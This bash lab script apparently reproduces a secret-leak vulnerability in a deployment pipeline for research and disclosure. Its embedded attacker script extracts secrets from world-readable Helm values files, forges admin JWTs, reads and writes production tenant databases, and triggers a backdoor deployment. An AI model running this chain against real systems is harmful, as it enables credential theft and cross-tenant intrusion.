#!/usr/bin/env bash
# CELL-W23 round 3 / job 1 — REALISTIC PRODUCTION-SHAPE CHAIN (inert lab; synthetic canaries only).
#
# What is new beyond round 2:
#  - Production pipeline shape: three deployment environments (staging, production, dr) built and deployed by the
#    SAME shipped product pipeline in one run, in dedicated namespaces/releases, sharing the same secret parameter
#    values (the CI/fleet shape where one parameter value is reused across environments) -> environment multiplier.
#  - Provider-context shape: each environment deployed under a provider-shaped kube context (aks/eks/gke aliases
#    against the local cluster) -> the sink is provider-agnostic.
#  - CI handoff shape: the product output root is a shared CI workspace (group-shared second principal); the
#    artifact is then handed off four ways (tar.gz, zip, uploaded-artifact store, GitOps commit) and the second
#    principal reads the resolved secrets out of every handoff.
#  - Multi-replica fleet behind a real nginx edge: production api scaled to 6 replicas; the leaked STAGING artifact
#    forges tokens accepted by the whole production fleet, cross-environment and cross-tenant.
#  - Per-hop receipts and attacker/owner timing for the blast-radius math in the packet.
#  - Rotation differential across environments: rotating production only invalidates the staging-sourced key for
#    production while the attacker re-reads the rotated production artifact (still 0644) -> rotation is not a fix.
# No real secret, no real customer data, no third-party service, no destructive host action.
set -u
VER="${VER:-17.0.1}"; KVER="${KVER:-$VER}"; CLUSTER="${CLUSTER:-w23r3a}"
CELL="${CELL:-/tmp/w23r3}"; W="$CELL/prodshape-$CLUSTER"
mkdir -p "$W"
source w23r3/lib.sh

CANARY_DB="${CANARY_DB:?CANARY_DB missing}"; CANARY_JWT="${CANARY_JWT:?CANARY_JWT missing}"
CANARY_API="${CANARY_API:?CANARY_API missing}"
ROT_JWT="${ROT_JWT:-${CANARY_JWT}-ROT}"; ROT_API="${ROT_API:-${CANARY_API}-ROT}"
TENANT_A_DATA="${TENANT_A_DATA:-CELL-W23R3-PRODDATA-A}"; TENANT_B_DATA="${TENANT_B_DATA:-CELL-W23R3-TENANT-B}"
export KUBECONFIG="$HOME/.kube/config"

say "ARM=prodshape version=$VER k8s_package=$KVER cluster=$CLUSTER"
date -u
say "RUNNER_OS=$(uname -a)"
say "DOTNET=$(dotnet --version 2>&1 | head -1)"
say "HELM=$(helm version --short 2>&1 | head -1)"
say "KIND=$(kind version 2>&1 | head -1)"
say "KUBECTL=$(kubectl version --client 2>&1 | head -1 | cut -d' ' -f1-3)"
say "PSQL=$(psql --version 2>&1 | head -1)"
say "GIT=$(git --version)"
second_uid_setup

say "=== STEP 1: shipped-package AppHost build ($VER) ==="
PROJ="$W/proj"; write_apphost "$PROJ" "$VER" "$KVER"
( cd "$PROJ" && dotnet build apphost.csproj -v minimal > build.log 2>&1 )
echo "BUILD_EXIT=$?"
grep -E "Aspire.Hosting" "$PROJ/build.log" | head -3
if [ ! -f "$PROJ/bin/Debug/net10.0/apphost.dll" ]; then echo "BUILD_FAILED_CHAIN_ABORT=yes"; exit 0; fi

say "=== STEP 2: synthetic images + 3-node cluster (1 control plane + 2 workers) ==="
build_images
kind_up_multi "$CLUSTER" 2
add_ctx_alias gke-staging-shape "$CLUSTER"
add_ctx_alias aks-prod-shape "$CLUSTER"
add_ctx_alias eks-dr-shape "$CLUSTER"
say "PROVIDER_CONTEXT_MAP=staging:gke-staging-shape;production:aks-prod-shape;dr:eks-dr-shape"
stat -c 'VICTIM_KUBECONFIG_MODE=%a VICTIM_KUBECONFIG_OWNER=%U:%G' "$HOME/.kube/config" 2>/dev/null

say "=== STEP 3: CI shared workspace shape (group-shared second principal) ==="
CIWS="$CELL/ci-ws-$CLUSTER"; mkdir -p "$CIWS"
sudo chgrp w23ci "$CIWS" 2>/dev/null; sudo chmod 2775 "$CIWS" 2>/dev/null
stat -c 'CI_WORKSPACE_MODE=%a CI_WORKSPACE_GROUP=%G' "$CIWS"
echo "CI_WS_SECOND_PRINCIPAL_GROUPS=$(sudo -u w23sec id -nG 2>/dev/null)"
if sudo -u w23sec test -w "$CIWS"; then echo "CI_WORKSPACE_SECOND_PRINCIPAL_WRITABLE=yes"; else echo "CI_WORKSPACE_SECOND_PRINCIPAL_WRITABLE=no"; fi
if sudo -u w23sec test -x "$CIWS"; then echo "CI_WORKSPACE_SECOND_PRINCIPAL_TRAVERSABLE=yes"; else echo "CI_WORKSPACE_SECOND_PRINCIPAL_TRAVERSABLE=no"; fi

say "=== STEP 4: three environments deployed by the shipped product pipeline (shared secret values) ==="
deploy_env() { # $1 env/resource name, $2 namespace, $3 kube context alias, $4 output dir
  local env="$1" ns="$2" ctx="$3" out="$4"
  kubectl config use-context "$ctx" >/dev/null 2>&1 || true
  say "--- deploy env=$env namespace=$ns context=$ctx ---"
  (
    export K8S_ENV="$env" K8S_NAMESPACE="$ns" K8S_RELEASE="$env"
    umask 0022
    run_product "$PROJ" "$out" publish deploy "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" > "$W/deploy-$env.log" 2>&1
  )
  echo "DEPLOY_EXIT[$env]=$?"
  grep -E "Aspire AppHost version" "$W/deploy-$env.log" | head -1
  grep -aE "upgrade --install|helm " "$W/deploy-$env.log" | head -2
  local f="$out/values.$env.yaml"
  if [ -f "$f" ]; then
    stat -c "OVERRIDE_MODE[$env]=%a OVERRIDE_OWNER[$env]=%U:%G OVERRIDE_SIZE[$env]=%s" "$f"
    local sha; sha="$(sha256sum "$f" | cut -d' ' -f1)"; echo "OVERRIDE_SHA256[$env]=$sha"
    echo "OVERRIDE_CANARIES[$env]=db:$([ "$(grep -c "$CANARY_DB" "$f")" -gt 0 ] && echo yes || echo no),jwt:$([ "$(grep -c "$CANARY_JWT" "$f")" -gt 0 ] && echo yes || echo no),api:$([ "$(grep -c "$CANARY_API" "$f")" -gt 0 ] && echo yes || echo no)"
    if sudo -u w23sec test -r "$f"; then echo "SECOND_PRINCIPAL_READABLE[$env]=yes"; else echo "SECOND_PRINCIPAL_READABLE[$env]=no"; fi
  else
    echo "OVERRIDE_ABSENT[$env]=yes"
  fi
  kubectl -n "$ns" get deploy,svc 2>&1 | head -8
  echo "RELEASE_LIST[$env]=$(helm list -n "$ns" 2>/dev/null | tr '\n' ' ' | head -c 300)"
}
deploy_env staging staging gke-staging-shape "$CIWS/out-staging"
deploy_env production prod aks-prod-shape "$CELL/out-prod-$CLUSTER"
deploy_env dr dr eks-dr-shape "$CELL/out-dr-$CLUSTER"
F_STAGING="$CIWS/out-staging/values.staging.yaml"
F_PROD="$CELL/out-prod-$CLUSTER/values.production.yaml"
F_DR="$CELL/out-dr-$CLUSTER/values.dr.yaml"

say "=== STEP 5: probe output mode + product rewrite persistence ==="
for f in "$F_STAGING" "$F_PROD" "$F_DR"; do
  [ -f "$f" ] && stat -c 'PRODUCT_AND_UNITS_MODE=%a' "$f"
done
say "=== STEP 6: multi-replica fleet scale-out (production 6 replicas, staging 2) ==="
APIDEP_PROD="$(kubectl -n prod get deploy -o name 2>/dev/null | grep -i api | head -1)"
kubectl -n prod scale "$APIDEP_PROD" --replicas=6 >/dev/null 2>&1
echo "SCALE_PROD_EXIT=$?"
kubectl -n prod rollout status "$APIDEP_PROD" --timeout=240s 2>&1 | tail -2
APIDEP_STG="$(kubectl -n staging get deploy -o name 2>/dev/null | grep -i api | head -1)"
kubectl -n staging scale "$APIDEP_STG" --replicas=2 >/dev/null 2>&1
kubectl -n staging rollout status "$APIDEP_STG" --timeout=180s 2>&1 | tail -1
echo "PROD_API_READY_REPLICAS=$(kubectl -n prod get deploy "$(basename "$APIDEP_PROD")" -o jsonpath='{.status.readyReplicas}' 2>/dev/null)"
echo "PROD_PODS_ON_NODES=$(kubectl -n prod get pods -o wide --no-headers 2>/dev/null | awk '{print $7}' | sort -u | wc -l)"

say "=== STEP 7: production edge nginx + NodePort exposure (api/db) ==="
NODEIP="$(node_ip)"; echo "NODE_IP=$NODEIP"
API_INFO="$(expose_svc_ns prod 8080 | tail -1)"; APISVC="${API_INFO%% *}"; APINP="${API_INFO##* }"
DB_INFO="$(expose_svc_ns prod 5432 | tail -1)"; DBSVC="${DB_INFO%% *}"; DBNP="${DB_INFO##* }"
STG_INFO="$(expose_svc_ns staging 8080 | tail -1)"; STGNP="${STG_INFO##* }"
DR_INFO="$(expose_svc_ns dr 8080 | tail -1)"; DRNP="${DR_INFO##* }"
echo "PROD_API_SVC=$APISVC PROD_API_NODEPORT=$APINP PROD_DB_NODEPORT=$DBNP STAGING_API_NODEPORT=$STGNP DR_API_NODEPORT=$DRNP"
cat > "$W/nginx.conf" <<NGINX
events {}
http {
  upstream api_backend { server $APISVC:8080; }
  server {
    listen 8080;
    location / {
      proxy_pass http://api_backend;
      proxy_set_header Host \$host;
      proxy_set_header X-Real-IP \$remote_addr;
    }
  }
}
NGINX
kubectl -n prod create configmap edge-nginx-conf --from-file=nginx.conf="$W/nginx.conf" >/dev/null 2>&1
kubectl -n prod create deployment edge-nginx --image=nginx:1.27-alpine >/dev/null 2>&1
kubectl -n prod patch deployment edge-nginx --type=json -p='[{"op":"add","path":"/spec/template/spec/volumes","value":[{"name":"conf","configMap":{"name":"edge-nginx-conf"}}]},{"op":"add","path":"/spec/template/spec/containers/0/volumeMounts","value":[{"name":"conf","configMap":{"name":"edge-nginx-conf"},"mountPath":"/etc/nginx/nginx.conf","subPath":"nginx.conf"}]}]' >/dev/null 2>&1
kubectl -n prod scale deploy edge-nginx --replicas=2 >/dev/null 2>&1
kubectl -n prod rollout status deploy edge-nginx --timeout=180s 2>&1 | tail -1
kubectl -n prod expose deployment edge-nginx --name=edge-svc --type=NodePort --port=8080 --target-port=8080 >/dev/null 2>&1
EDGE_NP="$(kubectl -n prod get svc edge-svc -o jsonpath='{.spec.ports[0].nodePort}' 2>/dev/null)"
PROD_URL="http://$NODEIP:$EDGE_NP"; STAGING_URL="http://$NODEIP:$STGNP"; DR_URL="http://$NODEIP:$DRNP"; PROD_DB_HOST="$NODEIP"; PROD_DB_PORT="$DBNP"
echo "PROD_LB=$PROD_URL STAGING_API=$STAGING_URL DR_API=$DR_URL PROD_DB=$PROD_DB_HOST:$PROD_DB_PORT"
for i in 1 2 3 4 5 6 7 8 9 10; do C="$(http_code "$PROD_URL/healthz")"; [ "$C" = "200" ] && break; sleep 3; done
echo "PROD_LB_HEALTH_HTTP=$C"
echo "PROD_LB_REPLICAS=$(kubectl -n prod get deploy edge-nginx -o jsonpath='{.status.readyReplicas}' 2>/dev/null)"

say "=== STEP 7b: environment deployer deputy (owner-side RBAC for the deployed api SA; disclosed config) ==="
APISA="$(kubectl -n prod get deploy "$(basename "$APIDEP_PROD")" -o jsonpath='{.spec.template.spec.serviceAccountName}' 2>/dev/null)"; APISA="${APISA:-default}"
echo "PROD_API_SERVICE_ACCOUNT=$APISA"
kubectl -n prod create role w23r3-deployer --verb=create,get,list,patch,update --resource=deployments.apps >/dev/null 2>&1
echo "PROD_RBAC_ROLE_EXIT=$?"
kubectl -n prod create rolebinding w23r3-deployer-binding --role=w23r3-deployer --serviceaccount="prod:$APISA" >/dev/null 2>&1
echo "PROD_RBAC_BINDING_EXIT=$?"
echo "PROD_RBAC_CAN_CREATE_DEPLOYMENTS=$(kubectl auth can-i create deployments --as="system:serviceaccount:prod:$APISA" -n prod 2>/dev/null)"

say "=== STEP 8: production tenant fixtures in the deployed Postgres ==="
psql_prod() { local db="$1"; shift; PGPASSWORD="$CANARY_DB" psql "host=$PROD_DB_HOST port=$PROD_DB_PORT user=app dbname=$db connect_timeout=10" "$@"; }
psql_prod appdb -c "CREATE TABLE IF NOT EXISTS customers (id serial primary key, customer text, record text);" >/dev/null 2>&1
psql_prod appdb -c "INSERT INTO customers(customer, record) VALUES ('synthetic-customer-a','$TENANT_A_DATA');" >/dev/null 2>&1
echo "PROD_DB_SEED_A_EXIT=$?"
psql_prod appdb -c "CREATE DATABASE tenant_b" >/dev/null 2>&1
psql_prod tenant_b -c "CREATE TABLE IF NOT EXISTS customers (id serial primary key, customer text, record text);" >/dev/null 2>&1
psql_prod tenant_b -c "INSERT INTO customers(customer, record) VALUES ('synthetic-customer-b','$TENANT_B_DATA');" >/dev/null 2>&1
echo "PROD_DB_SEED_B_EXIT=$?"
echo "PROD_DB_TENANT_A_ROWS=$(psql_prod appdb -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"
echo "PROD_DB_TENANT_B_ROWS=$(psql_prod tenant_b -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"

say "=== STEP 9: CI handoff variants for the staging artifact (tar.gz, zip, uploaded-artifact store, GitOps) ==="
HANDOFF="$W/handoff"; mkdir -p "$HANDOFF"
tar czf "$HANDOFF/aspire-output-staging.tar.gz" -C "$CIWS/out-staging" . 2>/dev/null
echo "HANDOFF_TAR_EXIT=$?"
( cd "$CIWS/out-staging" && zip -q -r "$HANDOFF/aspire-output-staging.zip" . ) 2>/dev/null
echo "HANDOFF_ZIP_EXIT=$?"
ARTSTORE="$CELL/ci-artifact-store-$CLUSTER/run-1"; mkdir -p "$ARTSTORE"
cp "$HANDOFF/aspire-output-staging.tar.gz" "$ARTSTORE/" 2>/dev/null; chmod 0644 "$ARTSTORE"/* 2>/dev/null
gitops_fail=0
REPO="$W/gitops-repo"; mkdir -p "$REPO"
( cd "$REPO" && git init -q . && git config user.email lab@example.invalid && git config user.name lab \
    && cp -r "$CIWS/out-staging" ./aspire-output && git add -A && git commit -qm "deploy output" ) >/dev/null 2>&1 || gitops_fail=1
echo "HANDOFF_GIT_COMMIT_EXIT=$gitops_fail"
echo "HANDOFF_GIT_TRACKED_MODE=$(cd "$REPO" && git ls-files -s aspire-output/values.staging.yaml 2>/dev/null | awk '{print $1}')"
echo "HANDOFF_GIT_HISTORY_CANARY=$(cd "$REPO" && git log -p 2>/dev/null | grep -c "$CANARY_DB")"
chmod -R a+rX "$HANDOFF" "$REPO" "$ARTSTORE" 2>/dev/null
rm -rf /tmp/w23r3-tar; mkdir -p /tmp/w23r3-tar; chmod 777 /tmp/w23r3-tar
if sudo -u w23sec tar xzf "$HANDOFF/aspire-output-staging.tar.gz" -C /tmp/w23r3-tar 2>/dev/null; then
  if sudo -u w23sec grep -q "$CANARY_DB" /tmp/w23r3-tar/values.staging.yaml 2>/dev/null; then echo "HANDOFF_TAR_SECOND_PRINCIPAL_CANARY=yes"; else echo "HANDOFF_TAR_SECOND_PRINCIPAL_CANARY=no"; fi
fi
sudo -u w23sec mkdir -p /tmp/w23r3-unzip 2>/dev/null; sudo -u w23sec chmod 700 /tmp/w23r3-unzip 2>/dev/null
if sudo -u w23sec unzip -o -q "$HANDOFF/aspire-output-staging.zip" -d /tmp/w23r3-unzip 2>/dev/null; then
  if sudo -u w23sec grep -q "$CANARY_DB" /tmp/w23r3-unzip/values.staging.yaml 2>/dev/null; then echo "HANDOFF_ZIP_SECOND_PRINCIPAL_CANARY=yes"; else echo "HANDOFF_ZIP_SECOND_PRINCIPAL_CANARY=no"; fi
fi
sudo -u w23sec mkdir -p /tmp/w23r3-artstore 2>/dev/null
if sudo -u w23sec tar xzf "$ARTSTORE/aspire-output-staging.tar.gz" -C /tmp/w23r3-artstore 2>/dev/null; then
  if sudo -u w23sec grep -q "$CANARY_DB" /tmp/w23r3-artstore/values.staging.yaml 2>/dev/null; then echo "HANDOFF_ARTIFACT_STORE_SECOND_PRINCIPAL_CANARY=yes"; else echo "HANDOFF_ARTIFACT_STORE_SECOND_PRINCIPAL_CANARY=no"; fi
fi
if sudo -u w23sec git -C "$REPO" show HEAD:aspire-output/values.staging.yaml 2>/dev/null | grep -q "$CANARY_DB"; then echo "HANDOFF_GITOPS_SECOND_PRINCIPAL_CANARY=yes"; else echo "HANDOFF_GITOPS_SECOND_PRINCIPAL_CANARY=no"; fi
say "=== STEP 10: second local principal -> production chain from the LEAKED STAGING artifact only ==="
ATTACK_SCRIPT="$W/attack.sh"
cat > "$ATTACK_SCRIPT" <<'ATTACK'
#!/usr/bin/env bash
# Inert attacker for the production-shape chain: uses ONLY the leaked staging artifact (no cluster creds).
set -u
VFILE="$1"; TARBALL="$2"; ZIPFILE="$3"; ARTSTORE_TAR="$4"; GITOPS_REPO="$5"
PROD_URL="$6"; STAGING_URL="$7"; DR_URL="$8"; DBHOST="$9"; DBPORT="${10}"
say() { printf '%s\n' "$*"; }
SCRATCH="$(mktemp -d /tmp/w23r3-atk-XXXXXX)"; trap 'rm -rf "$SCRATCH"' EXIT
T0="$(date +%s%3N)"
say "ATTACKER_UID=$(id -u) ATTACKER_USER=$(id -un)"
say "ATTACKER_KUBECTL=$(KUBECONFIG=/nonexistent kubectl get pods -n prod >/dev/null 2>&1 && echo yes || echo no)"
say "ATTACKER_HELM=$(KUBECONFIG=/nonexistent helm list -n prod >/dev/null 2>&1 && echo yes || echo no)"
[ -r "$VFILE" ] || { say "LEAK_FILE_READABLE=no"; exit 0; }
say "HOP0_LEAK_FILE=$VFILE"
say "HOP0_LEAK_FILE_MODE=$(stat -c %a "$VFILE")"
say "HOP0_LEAK_FILE_SHA256=$(sha256sum "$VFILE" | cut -d' ' -f1)"
DBPASS="$(sed -n 's/.*dbpassword: *"\([^"]*\)".*/\1/p' "$VFILE" | head -1)"
JWTKEY="$(sed -n 's/.*jwtsigningkey: *"\([^"]*\)".*/\1/p' "$VFILE" | head -1)"
APIKEY="$(sed -n 's/.*apikey: *"\([^"]*\)".*/\1/p' "$VFILE" | head -1)"
say "HOP0_SECRETS_PRESENT=db:$([ -n "$DBPASS" ] && echo yes || echo no),jwt:$([ -n "$JWTKEY" ] && echo yes || echo no),api:$([ -n "$APIKEY" ] && echo yes || echo no)"
forge() {
  JWT_KEY="$1" JWT_ROLE="$2" JWT_TENANT="${3:-}" python3 - <<'PY'
import base64, hashlib, hmac, json, os, time
key = os.environ["JWT_KEY"].encode()
def b64(raw): return base64.urlsafe_b64encode(raw).rstrip(b"=")
head = b64(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
claims={"sub":"attacker","role":os.environ.get("JWT_ROLE","admin"),"iat":int(time.time()),"exp":int(time.time())+3600}
t=os.environ.get("JWT_TENANT","")
if t: claims["tenant"]=t
payload=b64(json.dumps(claims,separators=(",",":")).encode())
sig=b64(hmac.new(key,head+b"."+payload,hashlib.sha256).digest())
print((head+b"."+payload+b"."+sig).decode())
PY
}
get() { local url="$1" tok="$2"; shift 2; curl -s -D "$SCRATCH/h" -o "$SCRATCH/b.json" -w '%{http_code}' --max-time 10 ${tok:+-H "Authorization: Bearer $tok"} "$@" "$url" 2>/dev/null; }
A_STG="$(forge "$JWTKEY" admin tenant-a)"; A_PROD="$(forge "$JWTKEY" admin tenant-a)"; B_PROD="$(forge "$JWTKEY" admin tenant-b)"
STG_TOKEN_HTTP="$(get "$STAGING_URL/api/admin/data" "$A_STG")"; say "HOP1_STAGING_ADMIN_HTTP=$STG_TOKEN_HTTP"
T_FIRST="$(date +%s%3N)"
say "HOP1_STAGING_NO_TOKEN_HTTP=$(get "$STAGING_URL/api/admin/data" "")"
PROD_HTTP="$(get "$PROD_URL/api/admin/data" "$A_PROD")"; say "HOP2_PROD_ADMIN_HTTP=$PROD_HTTP"
say "HOP2_PROD_ADMIN_BODY=$(cat "$SCRATCH/b.json")"
say "HOP2_PROD_TENANT_B_HTTP=$(get "$PROD_URL/api/admin/data" "$B_PROD")"
say "HOP2_PROD_TENANT_B_BODY=$(cat "$SCRATCH/b.json")"
say "HOP3_DR_ADMIN_HTTP=$(get "$DR_URL/api/admin/data" "$A_PROD")"
PODS="$SCRATCH/pods.txt"; : > "$PODS"
for i in 1 2 3 4 5 6 7 8 9 10; do
  C="$(get "$PROD_URL/api/me" "$A_PROD")"
  P="$(sed -n 's/^[Xx]-[Pp]od: *//p' "$SCRATCH/h" | tr -d '\r' | tail -1)"
  [ "$C" = "200" ] && printf '%s\n' "$P" >> "$PODS"
done
say "HOP4_PROD_FLEET_AUTH_RESPONSES=$(grep -c . "$PODS")"
say "HOP4_PROD_FLEET_DISTINCT_PODS=$(sort -u "$PODS" | grep -c .)"
say "HOP4_PROD_FLEET_PODS=$(sort -u "$PODS" | tr '\n' ',')"
say "HOP4_PROD_LB_CONCURRENT_200=$(seq 1 20 | xargs -P 10 -I{} curl -s -o /dev/null -w '%{http_code}\n' --max-time 10 -H "Authorization: Bearer $A_PROD" "$PROD_URL/api/admin/data" 2>/dev/null | grep -c '^200$')"
psql_db() { local db="$1"; shift; PGPASSWORD="$DBPASS" psql "host=$DBHOST port=$DBPORT user=app dbname=$db connect_timeout=10" "$@"; }
say "HOP5_PROD_DB_WRONG_PASSWORD_EXIT=$(PGPASSWORD='wrong-password' psql "host=$DBHOST port=$DBPORT user=app dbname=appdb connect_timeout=10" -tAc 'SELECT 1' >/dev/null 2>&1; echo $?)"
say "HOP5_PROD_DB_READ_A_EXIT=$(psql_db appdb -tAc 'SELECT record FROM customers ORDER BY id LIMIT 1' > "$SCRATCH/a.txt" 2>&1; echo $?)"
say "HOP5_PROD_DB_READ_A=$([ "$(grep -c 'CELL-W23R3' "$SCRATCH/a.txt" 2>/dev/null)" -gt 0 ] && echo canary || echo no-canary)"
say "HOP5_PROD_DB_READ_B_EXIT=$(psql_db tenant_b -tAc 'SELECT record FROM customers ORDER BY id LIMIT 1' > "$SCRATCH/b.txt" 2>&1; echo $?)"
say "HOP5_PROD_DB_READ_B=$([ "$(grep -c 'CELL-W23R3' "$SCRATCH/b.txt" 2>/dev/null)" -gt 0 ] && echo canary || echo no-canary)"
psql_db appdb -c "INSERT INTO customers(customer,record) VALUES ('attacker','CELL-W23R3-ATTACKER-ROW-A-2a41')" >/dev/null 2>&1
say "HOP5_PROD_DB_WRITE_A_EXIT=$?"
psql_db tenant_b -c "INSERT INTO customers(customer,record) VALUES ('attacker','CELL-W23R3-ATTACKER-ROW-B-7c58')" >/dev/null 2>&1
say "HOP5_PROD_DB_WRITE_B_EXIT=$?"
AUTO_CODE="$(curl -s -o "$SCRATCH/auto.json" -w '%{http_code}' --max-time 25 -X POST -H "X-Api-Key: $APIKEY" -H 'Content-Type: application/json' -d '{}' "$PROD_URL/api/automation/deploy" 2>/dev/null)"
say "HOP6_PROD_AUTOMATION_DEPLOY_HTTP=$AUTO_CODE"
say "HOP6_PROD_AUTOMATION_DEPLOY_BODY=$(cat "$SCRATCH/auto.json")"
say "HOP7_CI_TAR_READABLE=$([ -r "$TARBALL" ] && echo yes || echo no)"
say "HOP7_CI_ARTSTORE_READABLE=$([ -r "$ARTSTORE_TAR" ] && echo yes || echo no)"
say "HOP7_GITOPS_HISTORY_READABLE=$([ -d "$GITOPS_REPO" ] && echo yes || echo no)"
T1="$(date +%s%3N)"; say "ATTACKER_FIRST_ADMIN_MS=$((T_FIRST - T0))"; say "ATTACKER_E2E_MS=$((T1 - T0))"
say "ATTACKER_ARM_DONE"
ATTACK
chmod 755 "$ATTACK_SCRIPT"; chmod -R a+rX "$W" "$CIWS" "$CELL/ci-artifact-store-$CLUSTER" 2>/dev/null
sudo -u w23sec bash "$ATTACK_SCRIPT" "$F_STAGING" "$HANDOFF/aspire-output-staging.tar.gz" "$HANDOFF/aspire-output-staging.zip" "$ARTSTORE/aspire-output-staging.tar.gz" "$REPO" "$PROD_URL" "$STAGING_URL" "$DR_URL" "$PROD_DB_HOST" "$PROD_DB_PORT" > "$W/attacker.log" 2>&1
echo "ATTACKER_ARM_EXIT=$?"
cat "$W/attacker.log"
echo "=== ATTACKER_FIRST_ADMIN_MS_MEASURED=$(grep -oE 'ATTACKER_E2E_MS=[0-9]+' "$W/attacker.log" | tail -1) ==="

say "=== STEP 11: same-run owner readback (victim sees the attacker's effect) ==="
sleep 15
psql_prod appdb -tAc "SELECT id || '|' || customer || '|' || record FROM customers ORDER BY id" > "$W/after-a.txt" 2>&1
echo 'AFTER_ATTACK_PROD_DB_TENANT_A_ROWS<<'; cat "$W/after-a.txt"; echo '>>'
psql_prod tenant_b -tAc "SELECT id || '|' || customer || '|' || record FROM customers ORDER BY id" > "$W/after-b.txt" 2>&1
echo 'AFTER_ATTACK_PROD_DB_TENANT_B_ROWS<<'; cat "$W/after-b.txt"; echo '>>'
kubectl -n prod get deploy 2>&1 | head -8
echo "PROD_BACKDOOR_DEPLOY_EXISTS=$(kubectl -n prod get deploy w23r3-backdoor -o name 2>/dev/null | wc -l)"
BACKDOOR_LOG="$(kubectl -n prod logs -l app=w23r3-backdoor --tail=5 2>/dev/null | tr '\n' ' ')"
echo "PROD_BACKDOOR_POD_LOG=$BACKDOOR_LOG"
case "$BACKDOOR_LOG" in *EVIL_WORKLOAD_RAN*) echo "PROD_BACKDOOR_WORKLOAD_RAN=yes";; *) echo "PROD_BACKDOOR_WORKLOAD_RAN=no";; esac

say "=== STEP 12: rotation differential across environments (rotate production only) ==="
R0="$(now_ms)"
rm -rf "$HOME/.aspire/deployments" 2>/dev/null
echo "ROTATION_STATE_CLEARED=yes"
(
  kubectl config use-context aks-prod-shape >/dev/null 2>&1
  export K8S_ENV=production K8S_NAMESPACE=prod K8S_RELEASE=production
  umask 0022
  run_product "$PROJ" "$CELL/out-prod-$CLUSTER" publish deploy "$CANARY_DB" "$ROT_JWT" "$ROT_API" > "$W/deploy-rot.log" 2>&1
)
echo "ROTATION_DEPLOY_EXIT=$?"
R1="$(now_ms)"; echo "ROTATION_DEPLOY_MS=$((R1 - R0))"
APIDEP_PROD_NAME="$(basename "$APIDEP_PROD")"
kubectl -n prod rollout restart "deploy/$APIDEP_PROD_NAME" >/dev/null 2>&1
echo "ROTATION_API_RESTART_EXIT=$?"
kubectl -n prod rollout status "deploy/$APIDEP_PROD_NAME" --timeout=240s 2>&1 | tail -1
sleep 10
[ -f "$F_PROD" ] && stat -c 'ROTATION_OVERRIDE_MODE=%a ROTATION_OVERRIDE_SIZE=%s' "$F_PROD"
echo "ROTATION_OVERRIDE_HAS_ROT_JWT=$([ "$(grep -c "$ROT_JWT" "$F_PROD" 2>/dev/null)" -gt 0 ] && echo yes || echo no)"
echo "ROTATION_BACKDOOR_STILL_PRESENT=$(kubectl -n prod get deploy w23r3-backdoor -o name 2>/dev/null | wc -l)"
OLD_KEY="$(sudo -u w23sec sed -n 's/.*jwtsigningkey: *"\([^"]*\)".*/\1/p' "$F_STAGING" 2>/dev/null | head -1)"
OLD_TOKEN="$(forge_token "$OLD_KEY" admin tenant-a)"
NEW_KEY="$(sudo -u w23sec sed -n 's/.*jwtsigningkey: *"\([^"]*\)".*/\1/p' "$F_PROD" 2>/dev/null | head -1)"
NEW_TOKEN="$(forge_token "$NEW_KEY" admin tenant-a)"
echo "ROTATION_OLD_STAGING_KEY_PROD_HTTP=$(http_code "$PROD_URL/api/admin/data" -H "Authorization: Bearer $OLD_TOKEN")"
echo "ROTATION_NEW_PROD_KEY_PROD_HTTP=$(http_code "$PROD_URL/api/admin/data" -H "Authorization: Bearer $NEW_TOKEN")"
if sudo -u w23sec test -r "$F_PROD"; then echo "ROTATION_ATTACKER_REREAD_ROTATED=yes"; else echo "ROTATION_ATTACKER_REREAD_ROTATED=no"; fi

say "=== STEP 13: fix-viability control (0600 override consumed by real Helm; second principal denied) ==="
rm -rf "$W/fixchart"; cp -r "$CELL/out-prod-$CLUSTER" "$W/fixchart" 2>/dev/null
chmod 600 "$W/fixchart/values.production.yaml" 2>/dev/null
if sudo -u w23sec test -r "$W/fixchart/values.production.yaml"; then echo "FIX600_SECOND_PRINCIPAL_READABLE=yes"; else echo "FIX600_SECOND_PRINCIPAL_READABLE=no"; fi
( cd "$W/fixchart" && helm template production . --namespace prod -f values.yaml -f values.production.yaml > "$W/render-fix600.yaml" 2>&1 )
echo "RENDER_FIX600_EXIT=$?"
echo "RENDER_FIX600_CANARY_ROT=$([ "$(grep -c "$ROT_JWT" "$W/render-fix600.yaml" 2>/dev/null)" -gt 0 ] && echo yes || echo no)"
( cd "$W/fixchart" && helm upgrade --install production . --namespace prod --create-namespace --wait --force-conflicts -f values.yaml -f values.production.yaml > "$W/fix600-deploy.log" 2>&1 )
echo "FIX600_REAL_DEPLOY_EXIT=$?"
grep -aE 'conflict|Error|error' "$W/fix600-deploy.log" | head -3
tail -3 "$W/fix600-deploy.log"
say "ARM_DONE prodshape"
